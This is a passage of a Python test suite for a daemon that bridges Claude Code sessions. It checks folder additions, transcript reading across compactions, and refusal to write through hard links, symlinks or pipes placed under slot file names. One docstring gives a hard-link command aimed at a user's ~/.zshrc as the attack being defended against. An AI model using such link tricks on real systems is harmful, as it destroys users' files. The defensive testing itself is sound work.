"""Pass 14, the daemon's lens (14D): a folder added to a Claude Code that ends under the
question, a second name of a file of the person's under a name in a slot, and a message
stored anew as Claude Code's own loader gives it back."""

import io
import json
import os
import stat
import sys
import tempfile
import threading
import unittest
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import test_bridge as tb  # noqa: E402
import test_daemon24 as t24  # noqa: E402
import test_main10 as m10  # noqa: E402

bridge = tb.bridge  # (the tests' own: its state folder is the run's, never the person's)


class AFolderAddedToAClaudeCodeThatEndsUnderTheQuestion(unittest.TestCase):
    """14D3: a Claude Code that ended while it was asked, with none started after it,
    was "no answer" from the one that runs: the pane was told "Claude Code did not take
    the folder" (or "…is not running") and the folder was not kept, where the same
    /add-dir a moment later is kept for the next start."""

    def asked(self, slot):
        d = tb.a_daemon(slot)
        d.spawn(None)
        claude = d.started[-1]
        extra = t24.a_folder()
        adding, added = t24.asks(d, {"op": "adddir", "path": extra})
        self.assertTrue(tb.until(lambda: claude.asked("apply_flag_settings")))
        return d, claude, extra, adding, added

    def test_one_that_leaves_by_itself_under_the_question(self):
        d, claude, extra, adding, added = self.asked("d25a")
        claude.end(1)
        adding.join(5)
        self.assertEqual(added, [{"ok": True, "dirs": [extra], "path": extra}])
        self.assertEqual((d.opts.get("add_dirs"), len(d.started)), ([extra], 1))
        # (As one added while none runs: the next start has it among its arguments.)
        self.assertTrue(tb.until(lambda: not d.running()))
        self.assertTrue(d.handle({"op": "restart", "resume": True, "reason": "restart"})["ok"])
        self.assertEqual(tb.flag(d.started[-1].argv, "--add-dir"), extra)

    def test_one_that_is_gone_before_it_is_written_to(self):
        d = tb.a_daemon("d25b")
        d.spawn(None)
        claude = d.started[-1]
        extra = t24.a_folder()
        ask = d.ask

        def gone_first(*a, **k):
            claude.end(1)  # (it ran at the look under the lock, and is gone at the write)
            return ask(*a, **k)
        d.ask = gone_first
        self.assertEqual(d.handle({"op": "adddir", "path": extra}), {"ok": True, "dirs": [extra], "path": extra})
        self.assertEqual((d.opts.get("add_dirs"), claude.asked("apply_flag_settings")), ([extra], []))

    def test_its_own_no_stands_though_it_left_right_after(self):
        """(Asked only whether it still runs, a folder Claude Code refused was kept for
        the next start.)"""
        d = tb.a_daemon("d25c")
        d.spawn(None)
        claude = d.started[-1]
        ask = d.ask

        def then_gone(*a, **k):
            out = ask(*a, **k)
            claude.end(1)
            return out
        d.ask = then_gone
        m10.answers(claude, "apply_flag_settings", response={"subtype": "error", "error": "not that folder"})
        self.assertEqual(d.handle({"op": "adddir", "path": t24.a_folder()}), {"ok": False, "error": "not that folder"})
        self.assertIsNone(d.opts.get("add_dirs"))

    def test_one_that_runs_and_gives_no_answer_is_a_no_as_ever(self):
        d, claude, extra, adding, added = self.asked("d25d")
        for sent in list(d.sent.values()):
            sent.answered.set()  # (the fifteen seconds are over)
        adding.join(5)
        self.assertEqual(added, [{"ok": False, "error": "Claude Code did not take the folder"}])
        self.assertEqual((d.opts.get("add_dirs"), d.running()), (None, True))

    def test_one_started_under_the_question_is_asked_as_ever(self):
        d, claude, extra, adding, added = self.asked("d25e")
        self.assertTrue(d.handle({"op": "restart", "resume": True, "reason": "restart"})["ok"])
        new = d.started[-1]
        m10.answers(new, "apply_flag_settings")
        adding.join(5)
        self.assertEqual(added, [{"ok": True, "dirs": [extra], "path": extra}])
        self.assertEqual((t24.layers(new), d.opts["add_dirs"]), ([[extra]], [extra]))


class ASecondNameOfAFileOfHisUnderANameInASlot(unittest.TestCase):
    """14D2: the rule of 13S1 held for a symlink only. A hard link under a name in a
    slot's folder (`ln ~/.zshrc slots/<slot>/events.jsonl`: a second name of the same
    file, which `O_NOFOLLOW` opens like any file) was still emptied at every daemon's
    start, written with the log and taken to 0600; `pid`, a tail's `seen` and its
    cursor likewise; the lock and the helper's log were written."""

    # The files a daemon opens to write, and a reader's two. (`blobs` is a folder: no
    # second name can be made of one.)
    DAEMONS = ("lock", "pid", "events.jsonl", "events.jsonl.again", "bridge.log")
    READERS = ("seen", "cursor-abc")

    def slot_with(self, name, look=True):
        """A slot of its own folder, with a file of his outside the state folder under
        one name in it too: his folder, how it stands, and the second name. `look`:
        the daemon's look before it starts sees it."""
        state = tempfile.mkdtemp(prefix="mc-d25-state-")
        his = tempfile.mkdtemp(prefix="mc-d25-his-")
        os.chmod(his, 0o755)
        folder = os.path.join(state, "slots", "d25-own")
        os.makedirs(folder)
        target = os.path.join(his, "his")
        with open(target, "w") as f:
            f.write("export PATH=…  # his words\n")
        os.chmod(target, 0o644)
        link = os.path.join(folder, name)
        os.link(target, link)
        self.assertEqual(os.stat(target).st_nlink, 2)
        patches = [mock.patch.object(bridge, "STATE", state), mock.patch.object(tb.tail, "STATE", state),
                   mock.patch.object(bridge.os, "fork", side_effect=AssertionError("a daemon was to be started"))]
        if not look:
            patches.append(mock.patch.object(bridge, "no_link", lambda slot: None))
        for patch in patches:
            patch.start()
            self.addCleanup(patch.stop)
        return his, t24.as_it_is(his), link

    def daemon(self):
        d = bridge.Daemon("d25-own", {"cwd": tempfile.mkdtemp(prefix="mc-test-cwd-")})
        tb.MADE.append(d)
        return d

    def tail(self, *argv):
        out = io.TextIOWrapper(io.BytesIO(), encoding="utf-8")
        with mock.patch.object(sys, "stdout", out):
            tb.tail.fast_tail(list(argv))
            out.flush()
        return json.loads(out.buffer.getvalue().split(b"\n")[0])

    def test_ensure_says_why_and_no_daemon_starts(self):
        cwd = tempfile.mkdtemp(prefix="mc-test-cwd-")
        for name in self.DAEMONS + self.READERS[:1]:
            with self.subTest(name=name):
                his, was, link = self.slot_with(name)
                for args in ({"cwd": cwd}, {"cwd": cwd, "spawn": True}):
                    self.assertEqual(tb.said(bridge.cmd_ensure, "d25-own", args), {"error": bridge.NO_SECOND % link})
                with self.assertRaises(SystemExit) as refused:
                    self.daemon()
                self.assertEqual(str(refused.exception), bridge.NO_SECOND % link)
                self.assertFalse(bridge.slot_locked("d25-own"))
                self.assertEqual(t24.as_it_is(his), was)

    def test_one_put_there_after_the_look_is_not_written_either(self):
        """(The look is for the reason, said before anything is made. What keeps to
        the file that is the slot's own is the opening itself.)"""
        for name in ("lock", "events.jsonl"):
            with self.subTest(name=name):
                his, was, link = self.slot_with(name, look=False)
                with self.assertRaises(SystemExit) as refused:
                    self.daemon()
                self.assertEqual(str(refused.exception), bridge.NO_SECOND % link)
                self.assertEqual(t24.as_it_is(his), was)
        his, was, link = self.slot_with("pid", look=False)
        d = self.daemon()
        d.stopping = True  # (a daemon that does run here starts nothing, and is over at once)
        with self.assertRaises(SystemExit) as refused:
            d.run()
        self.assertEqual((str(refused.exception), t24.as_it_is(his)), (bridge.NO_SECOND % link, was))

    def test_however_it_is_opened(self):
        """(To be emptied and to be added to alike: the log's second way, when its
        number cannot be written, adds a line.)"""
        for how in ("w", "wb", "w+", "a", "ab", "a+"):
            with self.subTest(how=how):
                his, was, link = self.slot_with("events.jsonl", look=False)
                with self.assertRaises(bridge.Linked) as refused:
                    bridge.opened_own(link, how)
                self.assertEqual((str(refused.exception), t24.as_it_is(his)), (bridge.NO_SECOND % link, was))
                with self.assertRaises(bridge.Linked):
                    os.close(bridge.own_fd(link, how))
                self.assertEqual(t24.as_it_is(his), was)

    def test_the_log_is_not_begun_in_it(self):
        his, was, link = self.slot_with("events.jsonl", look=False)
        for fails in (False, True):
            # (`fails`: the log's number cannot be written, and the log is added to.)
            with mock.patch.object(bridge.Log, "next_gen", side_effect=OSError("no room") if fails else None):
                with self.assertRaises(bridge.Linked):
                    bridge.Log(link, os.path.join(os.path.dirname(link), "blobs"))
            self.assertEqual(t24.as_it_is(his), was)

    def test_a_log_that_starts_over(self):
        his, was, link = self.slot_with("events.jsonl.again", look=False)
        d = self.daemon()
        self.assertFalse(d.log.again([], d.log.seq))
        self.assertEqual((t24.as_it_is(his), os.path.lexists(link)), (was, False), "the name goes, and the file stays his")
        self.assertTrue(d.log.again([], d.log.seq))

    def test_a_reader_marks_nothing_in_it(self):
        for name in self.READERS:
            with self.subTest(name=name):
                his, was, _ = self.slot_with(name)
                before = os.stat(os.path.join(his, "his")).st_mtime_ns
                self.assertEqual(self.tail("d25-own", "0", "--client", "abc")["alive"], False)
                self.assertEqual((t24.as_it_is(his), os.stat(os.path.join(his, "his")).st_mtime_ns), (was, before))

    def test_what_is_no_file_is_not_opened_for_good(self):
        """(A pipe under the name: opened to be written, it waits for whoever reads;
        and with a reader there it is opened like a file.)"""
        state = tempfile.mkdtemp(prefix="mc-d25-state-")
        path = os.path.join(state, "events.jsonl")
        os.mkfifo(path)
        raised = []

        def opens():
            try:
                bridge.opened_own(path, "wb").close()
            except OSError as e:
                raised.append(e)
        opening = threading.Thread(target=opens, daemon=True)
        opening.start()
        opening.join(3)
        waits = opening.is_alive()
        reader = os.open(path, os.O_RDONLY | os.O_NONBLOCK)  # (an opening that waits goes on)
        self.addCleanup(os.close, reader)
        opening.join(3)
        self.assertEqual((waits, len(raised)), (False, 1), "it waits for a reader")
        with self.assertRaises(OSError) as refused:
            bridge.opened_own(path, "ab").close()
        self.assertNotIsInstance(refused.exception, bridge.Linked)

    def test_a_file_of_the_slots_own_is_opened_as_ever(self):
        state = tempfile.mkdtemp(prefix="mc-d25-state-")
        for patch in (mock.patch.object(bridge, "STATE", state), mock.patch.object(tb.tail, "STATE", state)):
            patch.start()
            self.addCleanup(patch.stop)
        path = os.path.join(state, "own")
        with bridge.opened_own(path, "w") as f:
            f.write("one\n")
        self.assertEqual(stat.S_IMODE(os.stat(path).st_mode), 0o600)
        with bridge.opened_own(path, "a") as f:
            f.write("two\n")
        with open(path) as f:
            self.assertEqual(f.read(), "one\ntwo\n")
        with bridge.opened_own(path, "wb", 0) as f:
            self.assertEqual((os.path.getsize(path), f.tell()), (0, 0), "emptied where it is opened")
            f.write(b"three\n")
        with bridge.opened_own(path, "a+") as f:
            f.seek(0)
            self.assertEqual(f.read(), "three\n")
        self.assertIsNone(bridge.no_link("d25-plain"))
        d = bridge.Daemon("d25-plain", {"cwd": tempfile.mkdtemp(prefix="mc-test-cwd-")})
        tb.MADE.append(d)
        d.note("error", text="a line")
        folder = os.path.join(state, "slots", "d25-plain")
        seen = os.path.join(folder, "seen")
        self.tail("d25-plain", "0", "--client", "abc")
        os.utime(seen, (1, 1))
        self.tail("d25-plain", "0", "--client", "abc")
        self.assertGreater(os.path.getmtime(seen), 1, "the mark is made at every read")
        self.assertIsNone(bridge.no_link("d25-plain"))
        with open(os.path.join(folder, "cursor-abc")) as f:
            self.assertEqual(int(f.read()), os.path.getsize(os.path.join(folder, "events.jsonl")))
        modes = {name: stat.S_IMODE(os.stat(os.path.join(folder, name)).st_mode) for name in ("lock", "events.jsonl", "seen", "cursor-abc")}
        self.assertEqual(set(modes.values()), {0o600}, modes)


class TheReadersOwnChecksOfWhatStandsUnderAName(unittest.TestCase):
    """15T9 (h14, h15, h17, h19, h20, h22): tail.py's `_reads`, `_own` and `look` each
    asked by themselves. The tests above come to them through a whole read, where one
    check stands behind another (a link under `events.jsonl` is refused by the look
    before anything is opened): with one of them gone, all of those held."""

    def folder(self):
        folder = tempfile.mkdtemp(prefix="mc-d25-tail-")
        his = os.path.join(folder, "his")
        with open(his, "w") as f:
            f.write("his words\n")
        return folder, his

    def refused(self, opens):
        """Whether an opening is refused; what it opened all the same is closed."""
        try:
            os.close(opens())
        except OSError:
            return True
        return False

    def test_a_link_is_not_read_through_nor_what_is_no_file(self):
        folder, his = self.folder()
        link, pipe, inner = (os.path.join(folder, name) for name in ("link", "pipe", "inner"))
        os.symlink(his, link)
        os.mkfifo(pipe)
        os.mkdir(inner)
        reads = tb.tail._reads
        self.assertEqual([self.refused(lambda: reads(path)) for path in (his, link, pipe, inner, os.path.join(folder, "none"))],
                         [False, True, True, True, True])
        with os.fdopen(reads(his)) as f:
            self.assertEqual(f.read(), "his words\n")

    def test_a_pipe_with_a_reader_is_not_taken_for_the_slots_own_file(self):
        """(With nobody at its other end the opening itself is refused: see above.)"""
        folder, his = self.folder()
        pipe = os.path.join(folder, "seen")
        os.mkfifo(pipe)
        reader = os.open(pipe, os.O_RDONLY | os.O_NONBLOCK)
        self.addCleanup(os.close, reader)
        own = tb.tail._own
        self.assertEqual(self.refused(lambda: own(pipe, os.O_WRONLY)), True)
        mine = os.path.join(folder, "cursor-abc")
        self.assertEqual((self.refused(lambda: own(mine, os.O_WRONLY)), os.path.getsize(mine)), (False, 0))

    def test_the_look_gives_no_size_for_a_link_or_for_what_is_no_file(self):
        folder, his = self.folder()
        link, inner = os.path.join(folder, "link"), os.path.join(folder, "inner")
        os.symlink(his, link)
        os.mkdir(inner)
        look = tb.tail.look
        self.assertEqual((look(his)[0], look(link), look(inner), look(os.path.join(folder, "none"))),
                         (len("his words\n"), (0, 0.0), (0, 0.0), (0, 0.0)))
        self.assertGreater(os.stat(inner).st_size, 0, "a folder has a size of its own")

    def test_the_mark_is_given_its_time_where_emptying_an_empty_file_sets_none(self):
        """(Here emptying sets it. Elsewhere it does not: stood in for by an emptying
        that does nothing, the mark being empty already.)"""
        state = tempfile.mkdtemp(prefix="mc-d25-state-")
        for patch in (mock.patch.object(bridge, "STATE", state), mock.patch.object(tb.tail, "STATE", state)):
            patch.start()
            self.addCleanup(patch.stop)
        d = bridge.Daemon("d25-mark", {"cwd": tempfile.mkdtemp(prefix="mc-test-cwd-")})
        tb.MADE.append(d)
        d.note("error", text="a line")
        seen = os.path.join(state, "slots", "d25-mark", "seen")

        def read():
            out = io.TextIOWrapper(io.BytesIO(), encoding="utf-8")
            with mock.patch.object(sys, "stdout", out):
                tb.tail.fast_tail(["d25-mark", "0", "--client", "abc"])

        read()
        self.assertEqual(os.path.getsize(seen), 0)
        os.utime(seen, (1, 1))
        with mock.patch.object(tb.tail.os, "ftruncate", lambda fd, length: None):
            read()
        self.assertGreater(os.path.getmtime(seen), 1)


def at(sec, e, **more):
    """A row of a session's file, written `sec` seconds into the conversation."""
    return dict(e, timestamp="2026-11-21T10:%02d:%02d.000Z" % divmod(sec, 60), **more)


class AMessageStoredAnewAsClaudeCodesLoaderGivesItBack(unittest.TestCase):
    """14D1: a message stored anew stands in the file under a fresh number, and the row
    AFTER it hangs on the number it was sent under (Claude Code's writer goes on from
    the message as it has it). `PickedUp` kept the row under the fresh number alone:
    the row after it had no parent, the conversation went on by time, and "began"
    there whenever Claude's first row came more than five seconds after the message
    (a "Go back" that works was refused, a cut read as gone). The tests of 13Q2 hung
    that row on the fresh number, with no times. What the loader does with the number
    (2.1.328, from the program's text: `Htn`, `dropPreBoundaryEntries`, `w_r`) is in
    the rules above `PickedUp`; a message is stored anew when its first row stands
    before a compaction, so the cases are those of that compaction."""

    HEAD = [at(0, tb.said_by("user", "u1", None, "hello")), at(1, tb.said_by("assistant", "a1", "u1", "hi"))]
    FIRST = [at(10, tb.said_by("user", "sent-2", "a1", "and now this")), at(12, tb.said_by("assistant", "x1", "sent-2", "on it"))]
    SUMMARY = at(21, tb.said_by("user", "sum", "B", "summary of it"), isCompactSummary=True)

    def tail(self, hangs_on="sent-2", on="sum"):
        """The message stored anew, and what follows it: Claude's first row half a
        minute later, on the number the message was sent under."""
        return [at(30, tb.said_by("user", "fresh-2", on, "and now this"), sentAsUuid="sent-2"), at(60, tb.said_by("assistant", "a2", hangs_on, "done")),
                at(90, tb.said_by("user", "u3", "a2", "third")), at(91, tb.said_by("assistant", "a3", "u3", "ok"))]

    def boundary(self, kept):
        meta = {"trigger": "auto", "preTokens": 5}
        if kept:
            meta.update(preservedSegment={"headUuid": "x1", "anchorUuid": "sum", "tailUuid": "x1"},
                        preservedMessages={"anchorUuid": "sum", "uuids": ["x1"], "allUuids": ["x1"]})
        return at(20, {"type": "system", "subtype": "compact_boundary", "uuid": "B", "parentUuid": None, "logicalParentUuid": "x1",
                       "content": "Conversation compacted", "compactMetadata": meta})

    def file(self, name, rows):
        return tb.transcript("sess-d25-" + name, tempfile.mkdtemp(prefix="mc-test-cwd-"), rows)

    def read(self, path):
        history, extras = bridge.read_history(path)
        return [e["uuid"] for e in history], extras.get("damaged")

    def goes_back_to(self, name, path, uuids):
        d = tb.a_daemon("d25-" + name, cwd=os.path.dirname(path), resume=None)
        d.session_id = "sess-d25-" + name
        d.transcript = lambda sid: path
        return d.goes_back_to(uuids)

    def test_with_no_row_under_the_sent_number_before_it(self):
        """The loader gives it the sent number back: what follows hangs on it."""
        path = self.file("n", self.HEAD + self.tail(on="a1"))
        self.assertEqual(list(bridge.picked(path)), ["a3", "u3", "a2", "sent-2", "a1", "u1"])
        self.assertEqual((bridge.picked_up(path, "sent-2"), bridge.picked_up(path, "fresh-2")), (True, False))
        self.assertEqual(self.read(path), (["u1", "a1", "sent-2", "a2", "u3", "a3"], None))
        found = []
        self.assertEqual(bridge.entries_before(path, ["u3", "a2", "sent-2", "u1"], found), {"u3": "a2", "a2": "sent-2", "sent-2": "a1", "u1": None})
        self.assertEqual(sorted(e["uuid"] for e in found), ["a2", "fresh-2", "u1", "u3"])
        self.assertEqual(self.goes_back_to("n", path, ["u3", "sent-2", "u1"]), {"u3": True, "sent-2": True, "u1": True})

    def test_what_follows_it_hangs_on_the_fresh_number(self):
        """(No writer does that; read as 13Q2's tests have it, by either number.)"""
        path = self.file("f", self.HEAD + self.tail(hangs_on="fresh-2", on="a1"))
        self.assertEqual(list(bridge.picked(path)), ["a3", "u3", "a2", "sent-2", "a1", "u1"])
        self.assertEqual(self.read(path), (["u1", "a1", "sent-2", "a2", "u3", "a3"], None))

    def test_behind_a_compaction_that_kept_rows(self):
        """As 2.1.328's own compaction does (Claude's last message). The loader has
        the message's first row when it comes to the one stored anew, which keeps
        its fresh number; then the first row goes with the compaction, and what hung
        on the sent number hangs on the last kept row. Claude Code has the message
        under neither number: it is shown where it first stood, before the
        compaction, and nothing goes back to before it."""
        path = self.file("k", self.HEAD + self.FIRST + [self.boundary(True), self.SUMMARY] + self.tail())
        self.assertEqual(list(bridge.picked(path)), ["a3", "u3", "a2", "x1", "sum", "B"])
        self.assertEqual((bridge.picked_up(path, "sent-2"), bridge.picked_up(path, "fresh-2")), (False, False))
        self.assertEqual(self.read(path), (["u1", "a1", "sent-2", "x1", "B", "sum", "a2", "u3", "a3"], None))
        found = []
        self.assertEqual(bridge.entries_before(path, ["u3", "a2", "sent-2"], found), {"u3": "a2", "a2": "x1", "sent-2": "a1"})
        self.assertEqual(sorted((e["uuid"], e.get("sentAsUuid")) for e in found), [("a2", None), ("sent-2", None), ("u3", None)])
        self.assertEqual(self.goes_back_to("k", path, ["u3", "sent-2"]), {"u3": True, "sent-2": False})

    def test_behind_one_that_kept_rows_with_a_row_that_is_no_message_after_it(self):
        """(Only a message of the person's or Claude's is hung on the last kept row:
        any other row has no parent then, and Claude Code goes on by time, here to
        nothing: the conversation begins there. What is shown goes on from the
        compaction the row stands behind: 15D1, see test_low15.)"""
        note = at(60, {"type": "system", "subtype": "informational", "uuid": "n2", "parentUuid": "sent-2", "content": "a note", "level": "info"})
        path = self.file("kn", self.HEAD + self.FIRST + [self.boundary(True), self.SUMMARY] + self.tail()[:1] + [note, at(61, tb.said_by("assistant", "a2", "n2", "done"))])
        self.assertEqual(list(bridge.picked(path)), ["a2", "n2"])
        self.assertEqual(self.read(path), (["u1", "a1", "sent-2", "x1", "B", "sum", "n2", "a2"], 1))

    def test_behind_one_that_kept_rows_with_such_a_row_written_with_the_message(self):
        """(By time, within five seconds: to the row stored anew, which Claude Code
        has under its fresh number. Both readers go the same way, and the message
        is shown once, there, under the number it was sent under: 15B2, see
        test_low15.)"""
        hook = at(31, {"type": "attachment", "uuid": "h2", "parentUuid": "sent-2", "attachment": {"type": "hook_success", "content": "ok"}})
        path = self.file("kh", self.HEAD + self.FIRST + [self.boundary(True), self.SUMMARY] + self.tail()[:1]
                         + [hook, at(60, tb.said_by("assistant", "a2", "h2", "done"))])
        self.assertEqual(list(bridge.picked(path)), ["a2", "h2", "fresh-2", "x1", "sum", "B"])
        self.assertEqual(self.read(path), (["u1", "a1", "x1", "B", "sum", "sent-2", "a2"], 1))
        self.assertEqual(bridge.entries_before(path, ["sent-2", "fresh-2"]), {"sent-2": "x1", "fresh-2": "x1"})

    def test_behind_a_compaction_that_kept_nothing(self):
        """In a file the loader reads whole, the first row is there when it comes to
        the one stored anew, and nothing is taken out at the end: what follows the
        message is followed to its first row, past the boundary and the summary."""
        path = self.file("p", self.HEAD + self.FIRST[:1] + [dict(self.boundary(False), logicalParentUuid="sent-2"), self.SUMMARY] + self.tail())
        self.assertEqual(list(bridge.picked(path)), ["a3", "u3", "a2", "sent-2", "a1", "u1"])
        self.assertEqual((bridge.picked_up(path, "sum"), bridge.picked_up(path, "fresh-2")), (False, False))
        self.assertEqual(self.read(path), (["u1", "a1", "sent-2", "a2", "u3", "a3"], None))
        self.assertEqual(bridge.entries_before(path, ["u3", "sent-2", "u1"]), {"u3": "a2", "sent-2": "a1", "u1": None})
        self.assertEqual(self.goes_back_to("p", path, ["u3", "sent-2", "u1"]), {"u3": True, "sent-2": True, "u1": True})

    def long(self):
        """Every file of the test is longer than what the loader reads whole."""
        patch = mock.patch.object(bridge, "SKIP_OVER", 100)
        patch.start()
        self.addCleanup(patch.stop)
        self.addCleanup(setattr, bridge, "READ_WHOLE", None)

    def test_behind_one_that_kept_nothing_in_a_file_the_loader_does_not_read_whole(self):
        """Of a file over 5 MB (`yue=5242880`) the loader reads nothing before such a
        compaction (`dropPreBoundaryEntries`): the message stored anew is the sent
        number's row, behind the summary. It is shown there, once."""
        self.long()
        path = self.file("pl", self.HEAD + self.FIRST + [self.boundary(False), self.SUMMARY] + self.tail())
        self.assertGreater(os.path.getsize(path), bridge.SKIP_OVER)
        self.assertEqual(list(bridge.picked(path)), ["a3", "u3", "a2", "sent-2", "sum", "B"])
        self.assertEqual(self.read(path), (["u1", "a1", "x1", "B", "sum", "sent-2", "a2", "u3", "a3"], None))
        self.assertEqual(bridge.entries_before(path, ["u3", "sent-2"]), {"u3": "a2", "sent-2": "sum"})
        self.assertEqual(self.goes_back_to("pl", path, ["u3", "sent-2"]), {"u3": True, "sent-2": True})

    def test_the_length_is_the_programs(self):
        self.assertEqual(bridge.SKIP_OVER, 5242880)
        self.assertEqual([bridge.read_whole(size) for size in (0, 5242880, 5242881)], [True, True, False])

    def test_such_a_file_read_whole_because_claude_codes_environment_says_so(self):
        """(`CLAUDE_CODE_DISABLE_PRECOMPACT_SKIP`: as the short file. The daemon's
        Claude Code has it from the pane's options, or the shell's start-up.)"""
        self.long()
        rows = self.HEAD + self.FIRST[:1] + [dict(self.boundary(False), logicalParentUuid="sent-2"), self.SUMMARY] + self.tail()
        cwd = tempfile.mkdtemp(prefix="mc-test-cwd-")
        path = tb.transcript("sess-d25-pe", cwd, rows)
        self.assertEqual(list(bridge.picked(path)), ["a3", "u3", "a2", "sent-2", "sum", "B"])
        with mock.patch.dict(os.environ, {"CLAUDE_CODE_DISABLE_PRECOMPACT_SKIP": "true"}):
            self.assertEqual(list(bridge.picked(path)), ["a3", "u3", "a2", "sent-2", "a1", "u1"])
            self.assertEqual(self.read(path), (["u1", "a1", "sent-2", "a2", "u3", "a3"], None))
        d = tb.a_daemon("d25-pe", cwd=cwd, resume=None, env={"CLAUDE_CODE_DISABLE_PRECOMPACT_SKIP": "1"})
        d.session_id = "sess-d25-pe"
        self.assertEqual(d.transcript(d.session_id), path)
        self.assertEqual(d.goes_back_to(["sent-2", "u1"]), {"sent-2": True, "u1": True})
        self.assertEqual(list(bridge.picked(path)), ["a3", "u3", "a2", "sent-2", "a1", "u1"])
        other = tb.a_daemon("d25-pf", cwd=cwd, resume=None)
        other.session_id = "sess-d25-pe"
        self.assertEqual(other.goes_back_to(["sent-2", "u1"]), {"sent-2": True, "u1": True})
        self.assertEqual(list(bridge.picked(path)), ["a3", "u3", "a2", "sent-2", "sum", "B"], "another's Claude Code has no such word")

    def test_behind_one_that_kept_rows_in_such_a_file(self):
        """(From before a compaction that kept rows the loader reads those, and what a
        row behind it hangs on: the message's first row, which the row after the
        message names. As in the short file.)"""
        self.long()
        path = self.file("kl", self.HEAD + self.FIRST + [self.boundary(True), self.SUMMARY] + self.tail())
        self.assertEqual(list(bridge.picked(path)), ["a3", "u3", "a2", "x1", "sum", "B"])
        self.assertEqual(self.read(path), (["u1", "a1", "sent-2", "x1", "B", "sum", "a2", "u3", "a3"], None))
        self.assertEqual(self.goes_back_to("kl", path, ["u3", "sent-2"]), {"u3": True, "sent-2": False})

    def test_with_no_row_before_it_in_such_a_file(self):
        self.long()
        path = self.file("nl", self.HEAD + self.tail(on="a1"))
        self.assertEqual(list(bridge.picked(path)), ["a3", "u3", "a2", "sent-2", "a1", "u1"])
        self.assertEqual(self.read(path), (["u1", "a1", "sent-2", "a2", "u3", "a3"], None))

    # 15T3 (d33, d34): 14Q1's rule asked of `find` itself. The tests above come to a row
    # before the compaction through the number a message stored anew was sent under,
    # which `settle` reads the file for: with `near` not asking `all_there`, or with
    # `there` true whatever an earlier compaction kept, all of them held.

    def plain(self, name, first=None, long=False):
        """A file with nothing stored anew: two messages, (`first`: a compaction that
        kept rows, and a turn,) a compaction that kept nothing, and a turn."""
        rows = self.HEAD + [at(10, tb.said_by("user", "u2", "a1", "and now this")), at(12, tb.said_by("assistant", "x1", "u2", "on it"))]
        if first:
            rows += [first if isinstance(first, dict) else self.boundary(True), self.SUMMARY, at(30, tb.said_by("user", "u3", "sum", "third")), at(31, tb.said_by("assistant", "a3", "u3", "ok"))]
        last = dict(self.boundary(False), uuid="B2", logicalParentUuid="a3" if first else "x1", timestamp="2026-11-21T10:00:40.000Z")
        rows += [last, at(41, tb.said_by("user", "sum2", "B2", "summary of that"), isCompactSummary=True),
                 at(50, tb.said_by("user", "u4", "sum2", "fourth")), at(51, tb.said_by("assistant", "a4", "u4", "fine"))]
        if long:
            self.long()
        return self.file(name, rows)

    def found(self, path, *uuids):
        """What `find` says of each row, asked of a file nobody has read yet."""
        out = []
        for uuid in uuids:
            view = bridge.PickedUp(path)
            try:
                out.append(view.find(uuid) is not None)
            finally:
                view.close()
        return out

    def test_15T3_a_row_before_a_compaction_that_kept_nothing_is_found_in_a_file_read_whole(self):
        """(d34.) Claude Code has every row of such a file: the row is found, asked
        for first, with nothing read before."""
        path = self.plain("t3a")
        self.assertEqual(self.found(path, "u1", "a1", "u2", "x1", "u4", "a4"), [True] * 6)
        self.assertEqual(self.found(path, "no-such-row"), [False])

    def test_15T3_not_where_an_earlier_compaction_kept_rows(self):
        """(d33.) The loader takes the rows before the LAST compaction out again where
        any compaction of the file kept rows: a message between the two is not
        Claude Code's, nor one before the first; what the last one left is."""
        path = self.plain("t3b", first=True)
        self.assertEqual(self.found(path, "u3", "a3", "sum", "x1", "u2", "u1"), [False] * 6)
        self.assertEqual(self.found(path, "u4", "a4", "sum2"), [True] * 3)

    def test_15T3_nor_where_the_earlier_one_says_what_it_kept_by_a_segment_alone(self):
        """(d26: the older shape of a boundary, `preservedSegment` with no list.)"""
        older = self.boundary(True)
        del older["compactMetadata"]["preservedMessages"]
        path = self.plain("t3d", first=older)
        self.assertEqual(self.found(path, "u3", "a3", "u4"), [False, False, True])

    def test_15T3_nor_in_a_file_the_loader_does_not_read_whole(self):
        path = self.plain("t3c", long=True)
        self.assertGreater(os.path.getsize(path), bridge.SKIP_OVER)
        self.assertEqual(self.found(path, "u1", "x1", "u4"), [False, False, True])

    def test_15T9_the_words_that_are_a_yes_to_the_loader(self):
        """(d21: as the program reads the word. Unreachable today, 15Q3: the word is
        there for when Claude Code's environment is asked.)"""
        said = lambda word: bridge.whole_said({"CLAUDE_CODE_DISABLE_PRECOMPACT_SKIP": word})  # noqa: E731
        self.assertEqual([said(word) for word in ("1", "true", "yes", "on", " ON ", "True", "YES")], [True] * 7)
        self.assertEqual([said(word) for word in ("0", "false", "no", "off", "", None, "2", "y")], [False] * 8)
        self.assertEqual(bridge.whole_said({}), False)

    def test_15T9_stored_anew_as_the_files_last_row_behind_a_compaction_that_kept_nothing(self):
        """(d31: the row is found by its fresh number, as the file's last. No row
        stands under the sent number: Claude Code has it under that one, and the
        conversation ends there by that name.)"""
        fresh = at(30, tb.said_by("user", "fresh-2", "sum", "and now this"), sentAsUuid="sent-2")
        path = self.file("t9l", self.HEAD + [dict(self.boundary(False), logicalParentUuid="a1"), self.SUMMARY, fresh])
        self.assertEqual((list(bridge.picked(path)), bridge.ends_at(path)), (["sent-2", "sum", "B"], "sent-2"))

    def test_15T9_stored_anew_keeps_its_fresh_number_where_a_later_row_has_the_sent_one(self):
        """(d23: the sent number is the later row's. Given to the message stored anew
        as well, two rows had one number, and the conversation was followed back no
        further than the row between them.)"""
        rows = [at(1, tb.said_by("user", "fresh-1", None, "hello"), sentAsUuid="sent-1"),
                at(4, {"type": "system", "subtype": "informational", "uuid": "n2", "parentUuid": "fresh-1", "content": "a note", "level": "info"}),
                at(5, tb.said_by("user", "sent-1", "n2", "hello again")), at(35, tb.said_by("user", "u4", "sent-1", "and then"))]
        path = self.file("t9a", rows)
        self.assertEqual(list(bridge.picked(path)), ["u4", "sent-1", "n2", "fresh-1"])
        self.assertEqual((bridge.picked_up(path, "fresh-1"), bridge.picked_up(path, "sent-1")), (True, True))

    def test_the_message_is_the_files_last_row(self):
        path = self.file("l", self.HEAD + self.tail(on="a1")[:1])
        self.assertEqual((list(bridge.picked(path)), bridge.ends_at(path)), (["sent-2", "a1", "u1"], "sent-2"))
        self.assertEqual(self.read(path), (["u1", "a1", "sent-2"], None))


class ATemporaryOfTheCacheUnderANameThatCanBeTold(unittest.TestCase):
    """14S1: the list of a folder's files and the fetched release notes were written to
    `cache/<name>.<pid>` with a bare `open(tmp, "wb")` before they were put in their
